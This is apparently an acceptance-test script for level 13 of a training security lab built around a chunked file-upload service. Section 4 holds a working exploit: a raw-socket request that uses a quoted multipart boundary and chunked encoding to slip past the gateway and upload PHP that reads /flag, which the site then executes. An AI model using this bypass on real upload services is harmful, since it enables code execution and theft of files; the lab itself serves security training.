#!/usr/bin/env bash
# 第 13 关验收：正常分片与合并 / 预期链（引号 boundary + chunked 两侧切分差异）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8113
export LAB_EDGE_PORT="${LAB_EDGE_PORT:-19113}"
EDGE="http://127.0.0.1:${LAB_EDGE_PORT}"

echo "== 第 13 关 · Lantern Cloud 大文件分片 =="
lab_down; lab_up; lab_wait /healthz

wait_edge_status() {
  local url="$1" code='000'
  for _ in $(seq 1 100); do
    code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 2 "$url" 2>/dev/null || true)
    [ "$code" = "200" ] && break
    sleep 0.3
  done
  printf '%s' "$code"
}
wait_edge_file() {
  local url="$1" want="$2" out=''
  for _ in $(seq 1 100); do
    out=$(curl -sS --max-time 2 "$url" 2>/dev/null || true)
    case "$out" in *"$want"*) printf '%s' "$out"; return 0 ;; esac
    sleep 0.3
  done
  printf '%s' "$out"
}
post_redirect() {
  local url="$1"; shift
  local redir=''
  for _ in $(seq 1 20); do
    redir=$(curl -sS -o /dev/null -w '%{redirect_url}' "$@" "$url" 2>/dev/null || true)
    [ -n "$redir" ] && break
    sleep 0.3
  done
  printf '%s' "$redir"
}
json_get() { python3 -c "import json,sys;print(json.load(open(sys.argv[1])).get(sys.argv[2],''))" "$1" "$2"; }

printf '\n[1] 正常业务\n'
page=$(curl -sS "$BASE/")
assert_contains "$page" "大文件分片" "概览显示业务名称"
assert_contains "$page" "PHP 8.3" "概览显示站点运行时"
redir=$(post_redirect "$BASE/api/tasks" -d 'filename=manual.txt&total=2')
assert_contains "$redir" "/tasks/t-1" "创建任务返回任务页"
printf 'AAAA' > "$TMP/p0"; printf 'BBBB' > "$TMP/p1"
code=$(curl -sS -o "$TMP/c0.json" -w '%{http_code}' -F "chunk=@$TMP/p0;type=text/plain;filename=manual.txt" "$BASE/api/tasks/t-1/chunks/0" || true)
assert_eq "$code" "200" "第 0 片上传成功"
assert_eq "$(json_get "$TMP/c0.json" chunk)" "0" "响应回传块号"
etag0=$(json_get "$TMP/c0.json" etag)
assert_contains "$(curl -sS "$BASE/tasks/t-1")" "已上传 1/2" "任务页显示进度 1/2"
code=$(curl -sS -o "$TMP/c1.json" -w '%{http_code}' -F "chunk=@$TMP/p1;type=text/plain;filename=manual.txt" "$BASE/api/tasks/t-1/chunks/1" || true)
assert_eq "$code" "200" "第 1 片上传成功"
assert_contains "$(curl -sS "$BASE/tasks/t-1")" "已上传 2/2" "任务页显示进度 2/2"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -X POST "$BASE/api/tasks/t-1/merge" || true)
assert_contains "$redir" "/tasks/t-1?merged=1" "合并后回到任务页"
page=$(curl -sS "$BASE/tasks/t-1")
assert_contains "$page" "$EDGE/t-1/manual.txt" "任务页给出发布地址"
assert_eq "$(wait_edge_status "$EDGE/t-1/manual.txt")" "200" "交付站点提供合并文件"
assert_eq "$(curl -sS "$EDGE/t-1/manual.txt")" "AAAABBBB" "合并内容按块号顺序"
assert_eq "$(curl -sS "$BASE/download/t-1/manual.txt")" "AAAABBBB" "原始下载内容一致"

printf 'CCCC' > "$TMP/p0b"
code=$(curl -sS -o "$TMP/c0b.json" -w '%{http_code}' -F "chunk=@$TMP/p0b;type=text/plain;filename=manual.txt" "$BASE/api/tasks/t-1/chunks/0" || true)
assert_eq "$code" "200" "重传第 0 片成功"
etag0b=$(json_get "$TMP/c0b.json" etag)
if [ "$etag0" != "$etag0b" ]; then ok "重传后 ETag 变化"; else bad "重传后 ETag 未变化"; fi
curl -sS -o /dev/null -X POST "$BASE/api/tasks/t-1/merge" || true
assert_eq "$(curl -sS "$EDGE/t-1/manual.txt")" "CCCCBBBB" "重传后重新合并内容更新"

printf '\n[2] 反例\n'
curl -sS -o /dev/null -d 'filename=other.txt&total=1' "$BASE/api/tasks" || true
printf '<?php echo 1; ?>\n' > "$TMP/probe.php"
code=$(curl -sS -o "$TMP/deny.txt" -w '%{http_code}' -F "chunk=@$TMP/probe.php;type=application/octet-stream;filename=probe.php" "$BASE/api/tasks/t-2/chunks/0" || true)
assert_eq "$code" "403" "可执行扩展名分片被拒绝"
assert_contains "$(cat "$TMP/deny.txt")" "文件类型不在允许范围内" "拒绝文案为业务提示"
assert_not_contains "$(curl -sS "$BASE/tasks/t-2")" "probe.php" "被拒绝的分片没有入库"
assert_contains "$("${COMPOSE[@]}" logs lantern-13-gate 2>/dev/null || true)" "decision=deny" "网关日志记录拒绝决定"

printf '\n[3] 无剧透（预期链之前）\n'
lab_spoiler / /tasks "/tasks/t-1"

printf '\n[4] 预期链：引号 boundary 切分差异 → 首片文件名合并 → 站点执行\n'
curl -sS -o /dev/null -d 'filename=report.txt&total=1' "$BASE/api/tasks" || true
resp=$(python3 - "$PORT" <<'PY'
import socket, sys
port = int(sys.argv[1])
b = '----a b'
payload = "<?php echo file_get_contents('/flag'); ?>"
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="chunk"; filename="probe.php"\r\n'
    f'Content-Type: application/octet-stream\r\n\r\n{payload}\r\n'
    f'--{b}--\r\n'
).encode()
req = (
    f'POST /api/tasks/t-3/chunks/0 HTTP/1.1\r\n'
    f'Host: 127.0.0.1:{port}\r\n'
    f'Content-Type: multipart/form-data; boundary="{b}"; charset=utf-8\r\n'
    f'Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n'
).encode()
s = socket.create_connection(('127.0.0.1', port), timeout=5)
s.sendall(req)
for i in range(0, len(body), 17):
    piece = body[i:i + 17]
    s.sendall(('%x\r\n' % len(piece)).encode() + piece + b'\r\n')
s.sendall(b'0\r\n\r\n')
out = b''
while True:
    d = s.recv(4096)
    if not d:
        break
    out += d
sys.stdout.buffer.write(out)
PY
)
assert_contains "$resp" "200 OK" "分块传输的分片被接受"
assert_contains "$resp" "probe.php" "入库响应给出实际文件名"
assert_contains "$(curl -sS "$BASE/tasks/t-3")" "probe.php" "任务页显示首片文件名"
gate_logs=$("${COMPOSE[@]}" logs lantern-13-gate 2>/dev/null || true)
assert_contains "$gate_logs" 'boundary="----a b" parts=0' "网关按引号原样切分得到 0 个部件"
assert_contains "$gate_logs" "decision=allow" "网关因此放行"
app_logs=$("${COMPOSE[@]}" logs lantern-13-app 2>/dev/null || true)
assert_contains "$app_logs" "parts=1" "上传服务按标准 boundary 切出 1 个部件"
assert_contains "$app_logs" "name=probe.php" "上传服务记录实际文件名"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -X POST "$BASE/api/tasks/t-3/merge" || true)
assert_contains "$redir" "/tasks/t-3?merged=1" "恶意首片参与合并"
out=$(wait_edge_file "$EDGE/t-3/probe.php" "$FLAG")
assert_contains "$out" "$FLAG" "交付站点执行合并文件并输出目标内容"
raw=$(curl -sS "$BASE/download/t-3/probe.php")
assert_contains "$raw" "file_get_contents" "原始下载返回脚本内容"
assert_not_contains "$raw" "$FLAG" "原始下载不执行脚本"

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz
assert_contains "$(curl -sS "$BASE/")" "还没有任务" "重置后任务归零"
redir=$(post_redirect "$BASE/api/tasks" -d 'filename=again.txt&total=1')
assert_contains "$redir" "/tasks/t-1" "重置后创建任务仍然成立"
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "chunk=@$TMP/p0;type=text/plain;filename=again.txt" "$BASE/api/tasks/t-1/chunks/0" || true)
assert_eq "$code" "200" "重置后正常上传仍然成立"

lab_finish
